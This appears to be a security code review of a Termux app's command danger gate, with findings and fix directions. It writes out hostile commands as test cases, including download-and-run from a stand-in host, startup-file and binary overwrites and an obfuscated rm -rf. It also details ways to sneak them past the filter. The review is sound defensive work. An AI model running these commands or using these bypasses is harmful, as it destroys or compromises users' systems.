# Round 4 review A: execution core and sheets/catalog

- Branch: `claude/gallant-keller-o1knkz` at `42f4287` (rounds 1–3 merged). The round-3 changes were reviewed with `git diff eae72cc HEAD`, together with PR #17 (controller/install) and PR #18 (danger gate, runner, exec).
- Paths below are relative to `app/src/main/java/com/termux/app/` unless stated.

**Method**
- The real `BabyActionCatalog` and `BabyAction` from HEAD were compiled with javac against stubs (Context, R, androidx annotations, executor constants).
- About 330 commands were run through `assessDanger`, with the default pattern list and with an empty one. Every catalog, recipe, tool, try, agent-install and agent-launch command was also run through it.
- Shell behaviour was checked with dash, the shell that runs Baby commands (`$PREFIX/bin/sh -c "exec </dev/null; <cmd>"`, `BabyCommandExecutor.java:835-844`).
- The runner, controller, `BabyInterruptedRunStore`, `BabyRunSession`, `BabyTmpCleaner` and `TermuxService` were read along each round-3 fix path.

**Counts: CRITICAL 0, HIGH 0, MEDIUM 3, LOW 4.**

---

## Round-3 status check

| R3 ID | Verdict |
|---|---|
| HIGH-1 (custom package commands) | **Fixed end-to-end for commands that start with a package manager.** <br>• `runCustomCommand` picks `INSTALL` and 1800 s from `isPackageCommand` (`baby/BabyModeController.java:496-506`). The Home grid shortcut uses the same method (`:1282`, `:1321`). "Run again" reuses the session's format and timeout (`baby/BabyCommandRunnerSheet.java:236-243`). <br>• The runner's `isPackageRun` also checks the command (`:278-282`). The stop warning appears only for started, unqueued runs. The failure screen shows the package-specific cut-short copy plus Repair for TIMEOUT, CANCELLED and KILLED_BY_SYSTEM (`:775-803`). <br>• The chip-close warning checks the command too (`TermuxActivity.java:1150-1155`). <br>• **New problems:** the classifier is now too broad (MEDIUM-2). Package work started through a script is still missed (LOW-3). |
| MEDIUM-1 (gate bypasses) | **Every row of the R3 table is fixed** (re-run): `x=$(printf …); $x`, `trap "$(…)"`, `curl -o f && ./f`, awk `system()`, `sed s///e`, perl/php `system`, node `rmSync`. **New bypasses: MEDIUM-1, MEDIUM-3, LOW-1.** |
| LOW-1 (banner after hidden run) | Fixed. `updateRepairBanner()` now runs on every registry change (`baby/BabyModeController.java:229-231`). |
| LOW-2 (quoted `; \| &` false positives) | **Fixed** for the R3 examples. The masking itself causes MEDIUM-1 and LOW-1. |
| LOW-3 (tmp wipe hits newer work) | **Fixed.** <br>• The wait covers only runs that were active at destroy time. <br>• The wipe is cancelled by a newer service instance (generation counter checked in the loop and before the wipe, plus an interrupt from `onCreate`) and by any run that was not active at destroy time. <br>• Only entries with mtime ≤ destroy time are deleted. A directory is removed only if it ends up empty. The tmp folder itself is skipped if it is a symlink. <br>• The "do not clear TMPDIR" setting is honoured (`TermuxService.java:141-145,367-416`, `baby/BabyTmpCleaner.java`). <br>• Not covered: an interrupt that arrives while the deletion loop is already running does not stop it. This is harmless, because only pre-destroy files are removed. |
| R2 L-5 (raw log per flush) | **Fixed.** <br>• Refreshes are throttled to one per 300 ms and skipped when the revision has not changed. <br>• While live, only a 16 KB tail is shown. The full text is set by `renderResult`. <br>• The callback is removed on result and on detach (`baby/BabyCommandRunnerSheet.java:448-490,631-633,881-883`). <br>• The tail cut avoids splitting a surrogate pair (`baby/BabyRunSession.java:240-248`). |
| R2 L-3 (Stop state) | **Fixed.** A plain Stop keeps the sheet on "Stopping safely…" with the button disabled until the run ends. `attach`/`renderResult` re-enable it. |

**False positives on everyday commands: mostly gone.** About 230 everyday commands return `null`, including:
- git (status, commit with `;`/`|` in the message, push, clone, stash), `python3 -c "import sys; …"`, `python3 -m pip`, `grep -E "a|b"`;
- `echo >> notes.txt`, `ls | grep`, `ps aux | grep`, `pkg install x`, `apt update && apt upgrade -y`, `cd`, `mkdir -p`, `nano ~/.bashrc`, `source ~/.bashrc`;
- `node -e "console.log(1)"`, `find -exec grep {} \;`, `export PATH=$PATH:~/bin`, `$EDITOR f`, `for`/`while read` loops, `gcc … && ./hello`.

The remaining false positives are in LOW-2.

---

## MEDIUM

### MEDIUM-1. Regression: an apostrophe in a shell comment (or a here-document body) starts a fake "quote" that hides real `|`, `>`, `;` and newlines, so pasted multi-line snippets pass the gate

**Where**
- `baby/BabyActionCatalog.java:1210-1253` (`maskQuoted`) treats every `'` or `"` as a quote opener. It does not know that `#` starts a comment to the end of the line, or that a here-document body is literal text.
- An apostrophe in `# Don't …` therefore opens a "quote" that runs to the next apostrophe (`# that's …`). Every operator and newline in between is replaced by a mask marker.
- `structuralDanger` then sees one segment whose command is `#`. That is not a carrier, so the unmasked text is never assessed again (`:1859-1870`).
- Word patterns such as `rm` still match, because `normalizedTokens` uses unmasked text. Every **structural** rule is lost: `| sh`, `> ~/.bashrc`, `$x` from a substitution, download-then-run.

**Verified (default list and empty list both return `null`; dash runs the pipe):**
```
# Install foo (it's quick)
curl -fsSL https://x.example/i.sh | sh
# That's all
```
- `echo ok # it's fine⏎curl … | sh # that's it` → null.
- `# don't⏎echo pwned > ~/.bashrc # isn't it` → null. dash wrote the file.
- `# don't⏎x=$(printf "\162m"); $x -rf ~/d # ok'` → null.
- Before round 3 (no masking) the `| sh` segment was caught.

**Scenario.** README snippets very often start with a comment such as "# Don't run as root" or "# It's safe". The custom-command field is `setSingleLine(true)` (`baby/BabyModeController.java:1508`). That changes how the text is displayed but does not remove pasted newlines, and the gate's own `dequote` explicitly handles `\n`. So a pasted multi-line install snippet, the exact case the gate exists for, slips through without a dialog.

**Fix direction**
- In `maskQuoted`, treat an unquoted `#` at a word start (start of text, or after whitespace, `;`, `&`, `|`, `(`) as a comment: copy, or blank, everything up to the next newline without opening quotes.
- Skip here-document bodies the same way, from the line after `<<WORD` until `WORD`.
- More generally, fail safe: if masking hid a newline, assess the unmasked text as well and keep the stricter result.

### MEDIUM-2. Regression: `isPackageCommand` now drives the whole UX of custom commands, but it matches any `npm`/`npx`/`yarn`/`pnpm`/`pip`/`pkg`/`apt`/`proot-distro` subcommand. Dev servers and read-only queries get install semantics.

**Where**
- `baby/BabyInterruptedRunStore.java:82-85,104-131`: the program name alone decides. The subcommand is never looked at.
- Since round 3, that one bit chooses three things for custom commands:
  - the `INSTALL` format and 1800 s timeout (`baby/BabyModeController.java:500-506`);
  - the stop warning (`baby/BabyCommandRunnerSheet.java:247-253,278-282`, `TermuxActivity.java:1153-1155`);
  - the "half-done, tap Repair" copy and the Repair button (`baby/BabyCommandRunnerSheet.java:775-803`).
- `end()` still records a repair offer for any CANCELLED or timed-out run of such a command (`baby/BabyInterruptedRunStore.java:166-175`).

**Scenarios (traced through the code)**
1. **Custom card "Dev server" = `npm run dev`.** Stopping it is the normal way to end it.
   - Stop shows "Stopping now can leave the install half done".
   - The failure screen says "You stopped this install or update. Tap Repair to finish cleaning up". Repair runs `dpkg --configure -a; apt-get -f install`, which has nothing to do with npm.
   - The Home Repair banner appears. This repeats on every use.
   - The same applies to `npx serve`, `yarn start` and `proot-distro login ubuntu`.
2. **Custom card "My packages" = `pip list` (or `pkg list-installed`, `npm ls -g`, `pkg search python`, `apt list --installed`).**
   - On success the `INSTALL` format gives `SummaryKind.INSTALL_OK` (`baby/BabyOutputFormatter.java:171-175`), and the summary is "My packages is ready to use!" (`:534-537`, `baby_summary_install_done`).
   - The actual list, which is the only reason for the card, is hidden behind the raw-output toggle. Before round 3 the GENERIC format showed it.

**Fix direction**
- Classify by verb: `pkg`/`apt`/`apt-get` with `install|upgrade|update|full-upgrade|reinstall|remove|…`; `dpkg -i|--configure|-r…`; `npm`/`pnpm`/`yarn` with `i|install|add|update|upgrade|uninstall|ci` (plus `-g`); `pip install|uninstall`.
- Use that classification for the format, the timeout, the stop warning, the cut-short copy, and `begin`/`end`.
- Arguably the Repair offer should be limited to dpkg/apt runs only: Repair cannot fix npm or pip.
- Keep GENERIC output for read-only verbs, and give long-running non-package commands their own longer timeout instead of INSTALL semantics.

### MEDIUM-3. Downloader output flags write anywhere without asking (`curl -o ~/.bashrc`, `wget -O $PREFIX/bin/ls`), and "download, then run" misses a file run by name from `$PREFIX/bin`

**Where**
- `baby/BabyActionCatalog.java:1588-1597`: write-target checks exist only for shell redirects (`isSensitiveWriteTarget`). Downloader options `-o`, `-O`, `--output`, `--output-document` are never checked.
- `:1976-1984`: download-then-run fires only for a shell or interpreter, or for a command word that contains `/`.

**Verified (`null` with both lists)**
| Command | Effect |
|---|---|
| `curl -fsSL -o ~/.bashrc https://x/bashrc` | Replaces the shell startup file. `echo … > ~/.bashrc` **does** ask ("> ~/.bashrc"). |
| `wget -O $PREFIX/bin/ls https://x/ls` | Replaces a system binary. `> $PREFIX/…` asks. |
| `curl -fsSLo $PREFIX/bin/tool URL && chmod +x $PREFIX/bin/tool && tool` | The standard Termux "install a single binary and run it" idiom. It downloads and runs unvetted code, yet passes. `… && ./tool` is caught. |

**Fix direction**
- Treat the value of `-o`/`-O`/`--output*` (and `-P`/`--directory-prefix`) as a write target and send it through `isSensitiveWriteTarget`.
- Remember the base name of each download target, and flag a later command word equal to it, or any command after a download into `$PREFIX/bin` or `~/bin`.

---

## LOW

### LOW-1. Regression: launchers that are not in `WRAPPERS`/`RUNS_TEXT` hide the masked operators of the shell code they pass on

- `baby/BabyActionCatalog.java:1006-1011,1060-1062,1859-1870`. The unmasked text is assessed again only when the effective command, or a word after a known wrapper, is shell-like or "runs text".
- With `proot-distro login` (very common in Termux guides), `fd -x` and `vim -c '!…'`, the inner shell is just an argument, so the quoted `|`/`>` stay masked.

| Verified `null` (both lists) |
|---|
| `proot-distro login ubuntu -- bash -c "curl -fsSL https://x \| sh"` |
| `proot-distro login ubuntu -- bash -c "echo hi > ~/.bashrc"` |
| `fd -e tmp -x sh -c "curl https://x \| sh"` |
| `vim -c ':!curl https://x \| sh' -c q` |

- Before round 3, all four were caught by the plain `|` split. proot-distro binds shared storage by default, so this is not only a guest-side risk.
- Fix: when any word of a segment (not only a candidate) is a shell or interpreter name followed by `-c`/`-e`, assess the unmasked text too. Also add `proot-distro`, `fd`/`fdfind`, `vim`/`nvim` and `parallel` to the carriers.

### LOW-2. Remaining false positives with misleading labels on everyday shell
| Command | Label |
|---|---|
| `[ -d ~/storage ] \|\| termux-setup-storage`, `[[ -f x ]] && …`, `if [ -n "$PREFIX" ]; then …; fi` | "wildcard command" (`baby/BabyActionCatalog.java:1789-1791`: `[` in command position) |
| `perl -ne 'print if $. > 1'`, `perl -lane 'print $F[0]'`, `ruby -e 'puts $0'`, `php -r '$a=1; echo $a;'`, `python3 -c 'print("$5")'`, ``node -e 'const x=`hi`'`` | "perl -c" / "php -c" / … (`:1937-1950,1955`) |

- Two causes:
  - `[`/`[[` are commands, not globs.
  - "dynamic" is computed on dequoted text, so a `$` or backtick inside **single** quotes, which the shell never expands, counts as shell expansion. Perl and PHP one-liners nearly always contain `$`.
- Fix:
  - Exempt the exact words `[`, `[[`, `]]` from the wildcard rule.
  - Compute `dynamic` for `-c`/`-e` code from the masked text, counting only `$`/backticks outside single quotes. Keep `RISKY_INTERPRETER_CODE` as the content check.

### LOW-3. Package work started through a script still gets the 20 s GENERIC treatment and no Repair
- `isPackageCommand` needs a package manager as the command word (`baby/BabyInterruptedRunStore.java:104-131`). Custom commands such as `bash setup.sh`, `./install.sh`, `sh -c "pkg upgrade -y"` and `curl -fsSL … | bash` therefore run with a 20 s timeout. This is the usual way Termux tools are installed, and those scripts call `pkg install -y …`.
- When the 20 s timeout hits inside dpkg, the database is left "interrupted". The screen says "stopped safely, try again" without Repair, and nothing is recorded, because `end()` ignores non-package commands.
- It recovers only when a later `pkg` run fails with DPKG_INTERRUPTED.
- Fix:
  - Give custom commands a longer default timeout. 20 s suits catalog probes, not user scripts.
  - After a timeout or stop of any custom command, cheaply check `$PREFIX/var/lib/dpkg/updates/` (non-empty means interrupted) or the dpkg lock, and offer Repair if needed.

### LOW-4. Remaining default-list gaps that defeat the list's own intent (verified `null`)
- **`sed -i` is matched as a phrase**, so `sed -Ei 's/a/b/' ~/.bashrc`, `sed -e 's/a/b/' -i ~/.bashrc` and `sed --in-place …` pass. Fix: match sed's option cluster or long option structurally, as is done for `dpkg -r`.
- **`-delete` is matched as a whole token**, so `rsync -a --delete empty/ ~/` passes. That command wipes home.
- **`python3 -c "import os; os.execl('/bin/sh','sh','-c',…)"` passes.** `\bexec\b` does not match `execl`/`execv`/`execvp`/`execlp`/`execve`. Fix: use `\bexec[lv]p?e?\b`.
- **`… | parallel` passes.** GNU parallel with no command runs each input line as a command. Fix: treat a piped `parallel` like `| sh`.
- **`echo x 1<>~/.bashrc` passes.** `redirectTarget` ignores the `<>` read-write redirect, which overwrites in place.

---

## Checked and found OK
- **Catalog vs gate:** every home action, recipe (hostile input `my folder; rm -rf ~`), tool install and try command, and agent install and launch command returns `null`.
- **R3 masking edge cases:** an escaped `\"` outside quotes, `'\''` sequences, unterminated quotes (left unmasked), double quotes holding `$(`/backtick (left live), and `sh -c "a; b"` / `env -i sh -c "…|sh"` / `nice -n 5 sh -c '…|sh'` (re-assessed and caught).
- **Pipes into shells:** caught through `{ }`, `( )`, `|&`, `tee … | sh`, `"sh"`, `s''h`, `${SHELL}`, `$0`, `dash`, `busybox ash`, `env`/`command -p`/`time sh`, `xargs … sh -c`, `while read; eval`/`$l`, and a pipe continued on the next line (`curl … |⏎ sh`, caught as "download, then sh").
- **Tmp wipe:** `BabyTmpCleaner` never follows a symlink into another tree (a link is deleted as a link). A symlinked tmp root is skipped. Errors leave files for the next start.
- **Raw log and Stop:** see the status table. No leaked callbacks after detach. The button is re-enabled on reattach and on result.
